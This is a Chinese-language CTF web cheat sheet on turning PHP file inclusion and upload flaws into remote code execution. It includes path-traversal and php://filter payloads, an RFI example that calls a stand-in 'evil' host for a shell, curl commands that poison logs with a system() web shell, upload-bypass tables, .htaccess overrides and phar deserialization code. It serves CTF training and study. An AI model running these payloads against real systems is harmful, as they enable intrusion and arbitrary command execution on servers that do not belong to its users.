---
title: CTF Web - 文件包含与上传 RCE
categories: ["web"]
topics:
  - LFI
  - RFI
  - php://filter
  - log poisoning
  - upload bypass
  - phar
  - session
signals:
  - "?file="
  - "?page="
  - include
  - require
  - php://
  - phar://
  - upload
load_when: 题目有 include/require 参数、文件上传、路径拼接，需要 LFI→RCE、filter chain、日志/session 注入或上传绕过。
---

# CTF Web - 文件包含与上传 RCE

> **适用版本**: PHP 7.4–8.3，Apache 2.4，Nginx 1.18–1.26，常用框架 ThinkPHP/Laravel
> **最后更新**: 2026-11-28
> **覆盖**: LFI/RFI、PHP 包装器、php://filter 链、日志/session 注入、upload_progress、上传绕过、phar 反序列化
> **参考**: PHP 手册, php_filter_chain_generator, PayloadsAllTheThings, HackTricks, phpggc

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [LFI 的入口与限制](#lfi-的入口与限制)
  - [PHP 包装器](#php-包装器)
  - [php://filter 链](#phpfilter-链)
  - [日志与 session 注入](#日志与-session-注入)
  - [upload_progress 与临时文件](#upload_progress-与临时文件)
  - [文件上传绕过](#文件上传绕过)
  - [phar 反序列化](#phar-反序列化)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

题目给 `?file=xxx`/`?page=xxx`，或有一个上传点，往往能链到 RCE。先确认“能不能读文件”，再确认“能不能写文件”，最后把读写拼成执行。

五分钟内做完：

1. 测试 `?file=../../../../etc/passwd`、`php://filter/convert.base64-encode/resource=index.php`。
2. 看 `include`/`require` 是否拼接后缀（`.php`），决定截断/包装器策略。
3. 找写入口：上传、日志、session、缓存、模板、`/tmp`。
4. 看 PHP 版本与 `allow_url_include`（RFI 是否可用）。
5. 有上传就试扩展名/内容/解析绕过。

| 现象 | 推断 | 下一步 |
|---|---|---|
| `?file=` 直接报错路径 | LFI | 读 `/etc/passwd` 确认 |
| 加 `.php` 后缀 | 需截断/包装器 | `php://filter` 读源码 |
| `allow_url_include=On` | RFI | `?file=http://evil/shell.txt` |
| 上传后目录可访问 | 上传 RCE | 试 `.php`/`.phtml`/`.htaccess` |
| 上传后不可访问 | 需包含 | `phar://`/`zip://` + LFI |
| 有 `PHPSESSID` | session 注入 | 写 session 文件再包含 |

## 核心知识点

### LFI 的入口与限制

常见代码：

```php
include $_GET['file'];
include 'pages/' . $_GET['page'] . '.php';
```

限制与突破：

- **后缀拼接**：`php://filter` 不需要真实文件；`%00` 截断（PHP <5.3.4）；`/proc/self/fd/N` 绕过。
- **目录限制**：`../` 穿越；`....//` 过滤绕过；绝对路径。
- **白名单**：用包装器或 `data://`。
- **`open_basedir`**：限制目录，可用 `/proc/self/root` 或 `glob://` 探测。

读源码优先：`php://filter/convert.base64-encode/resource=index.php`，拿到源码找 flag/密钥/下一跳。

### PHP 包装器

| 包装器 | 用途 | 前提 |
|---|---|---|
| `php://filter` | 读/写文件（编码/转换） | 任意 |
| `php://input` | 读 POST body | `allow_url_include` 或 include |
| `data://` | 内联数据 | `allow_url_include=On` |
| `expect://` | 执行命令 | 安装 expect 扩展 |
| `zip://` / `phar://` | 读压缩包内文件 | 有上传 |
| `file://` | 本地文件 | 常规 |
| `http://` | RFI | `allow_url_include=On` |

`php://filter` 不仅能 base64，还能 `convert.iconv.*` 做字符集转换，组合成“任意内容生成”链。

### php://filter 链

核心思想：用 `convert.iconv` 的字符集转换把任意字节“搬”进文件开头，再配合 `base64` 过滤器生成合法 PHP 代码。典型链（生成 `<?php system($_GET[0]);?>`）：

```
php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|.../resource=shell.php
```

工具 `php_filter_chain_generator` 直接生成链：

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET[0]);?>'
```

把输出的 `php://filter/...` 作为 `?file=` 参数，即可让 include 执行任意代码（需要能写文件或包含流）。CTF 里常见“无上传、无日志”时的杀招。

### 日志与 session 注入

**日志**：把 PHP 代码写进 access log，再包含日志文件。

- Apache：`/var/log/apache2/access.log`，User-Agent 注入。
- Nginx：`/var/log/nginx/access.log`。
- 路径不确定时用 `phpinfo`/报错泄露。

**session**：`session.upload_progress` 或直接把 payload 写进 session 值。

```php
// 上传时自动写入 session
session.upload_progress.name = "PHP_SESSION_UPLOAD_PROGRESS"
// 文件：/tmp/sess_<PHPSESSID>，内容含 filename
```

包含 `/tmp/sess_xxx` 即可执行。注意 session 内容有前缀，payload 要能容忍。

### upload_progress 与临时文件

PHP 上传时临时文件在 `/tmp/phpXXXXXX`，请求结束删除。利用：

- 竞争：一边上传一边包含临时文件（`/tmp/php*` 爆破）；
- `session.upload_progress` 把文件名写进 session（更稳）；
- `php://input` 需要 `allow_url_include`。

### 文件上传绕过

| 检查 | 绕过 |
|---|---|
| 扩展名黑名单 | `.phtml`、`.php5`、`.phar`、`.pht`、大小写、双写 |
| 扩展名白名单 | `%00` 截断（老）、`.php.jpg` + 解析漏洞 |
| Content-Type | 改 `image/jpeg` |
| 文件头 magic | 加 GIF89a/PNG 头（polyglot） |
| 内容检测 | 图片马 + 包含 |
| 重命名 | 竞争/条件竞争 |
| `.htaccess` | 上传 `AddType application/x-httpd-php .jpg` |
| Nginx 解析 | `/upload/1.jpg/.php`（老版本） |

上传目录可访问时，直接访问 shell；不可访问时用 LFI 包含。

### phar 反序列化

`phar://` 会触发 phar 元数据反序列化。即使没有 `unserialize`，只要存在 `phar://` 包含点就能触发 POP 链。

构造：

```php
$p = new Phar('evil.phar');
$p->startBuffering();
$p['x'] = 'test';
$p->setStub('<?php __HALT_COMPILER(); ?>');
$p->setMetadata($obj);   // 恶意对象
$p->stopBuffering();
```

把 `evil.phar` 改名成 `.jpg` 上传，再用 `phar://upload/evil.jpg/x` 触发。PHP 8 对 phar 元数据有额外校验，需注意 stub 格式。

## 攻击链与解题流程

### Step 1：确认包含点

`?file=`/`?page=`/模板名；试相对路径与 `php://filter` 读源码。

### Step 2：读源码找线索

base64 读 `index.php`、`config.php`、`flag.php`；找过滤规则、上传路径、密钥。

### Step 3：找写入口

上传、日志、session、缓存、SQL 注入写文件（`INTO OUTFILE`）。

### Step 4：构造执行

- 上传可执行扩展名 → 直接访问；
- 上传不可执行 → `phar://`/`zip://` 包含；
- 无写入口 → filter chain 或日志包含。

### Step 5：绕过防护

按黑名单换扩展名/内容；有 `open_basedir` 用 `/proc/self/root`；有 WAF 用编码/分块。

### Step 6：拿 flag

执行 `system('cat /flag')`；或读环境变量/配置。

## 常见变体与绕过

- **ThinkPHP/Laravel**：已知 LFI/反序列化链，配合 `phpggc`。
- **Nginx 临时文件**：`/var/lib/nginx/body` 竞争。
- **Pearcmd**：`/usr/local/lib/php/pearcmd.php` 写文件（`?+config-create+...`）。
- **`/proc/self/environ`**：UA 注入环境变量。
- **日志轮转**：包含 `.log.1`/`.gz`。
- **`zip://`**：上传 zip，包含内部 php。

## 工具与脚本模板

```bash
# 1. 读源码
curl 'http://target/?file=php://filter/convert.base64-encode/resource=index.php' | base64 -d

# 2. filter chain 生成
python3 php_filter_chain_generator.py --chain '<?php system($_GET[0]);?>'

# 3. 日志包含
curl -A '<?php system($_GET[0]);?>' 'http://target/'
curl 'http://target/?file=/var/log/apache2/access.log&0=id'

# 4. phar 生成
php -d phar.readonly=0 make_phar.php
```

```php
// 5. .htaccess 上传内容
AddType application/x-httpd-php .jpg
```

```python
# 6. 临时文件竞争
import threading, requests
def race():
    while True:
        requests.get('http://target/?file=/tmp/php123456')
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| 包含报 “failed to open stream” | 路径/后缀不对 | 用绝对路径/包装器 |
| `php://filter` 无输出 | 被过滤 | 换编码链/双重编码 |
| 上传后被重命名 | 随机名 | 包含前先列目录/爆破 |
| phar 不触发 | PHP 8 校验/stub 错 | 用合法 stub，确认包含点 |
| session 包含无执行 | 内容有前缀 | payload 前加 `?>` 或注释 |
| filter chain 太长 | 参数长度限制 | 分段/换短链 |

验证：先确认能读 `/etc/passwd`，再确认写入口，最后确认执行；每步用独立请求验证。

## 进阶方向

- php://filter 链的自动化构造与最短化。
- PHP 8 phar 校验绕过。
- Nginx/Apache 解析漏洞版本矩阵。
- 框架路由导致的 LFI（ThinkPHP）。
- 与反序列化链组合（`knowledge/web-deserialization.md`）。

## 参考来源

- [PHP 包装器](https://www.php.net/manual/en/wrappers.php) — 访问于 2026-11-28
- [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) — 访问于 2026-11-28
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) — 访问于 2026-11-28
- [HackTricks File Inclusion](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html) — 访问于 2026-11-28
- [phpggc](https://github.com/ambionics/phpggc) — 访问于 2026-11-28
- [PHP phar 文档](https://www.php.net/manual/en/phar.using.object.php) — 访问于 2026-11-28
- [PortSwigger Path Traversal](https://portswigger.net/web-security/file-path-traversal) — 访问于 2026-11-28
- [PHP 手册](https://www.php.net/manual/en/) — 访问于 2026-11-28
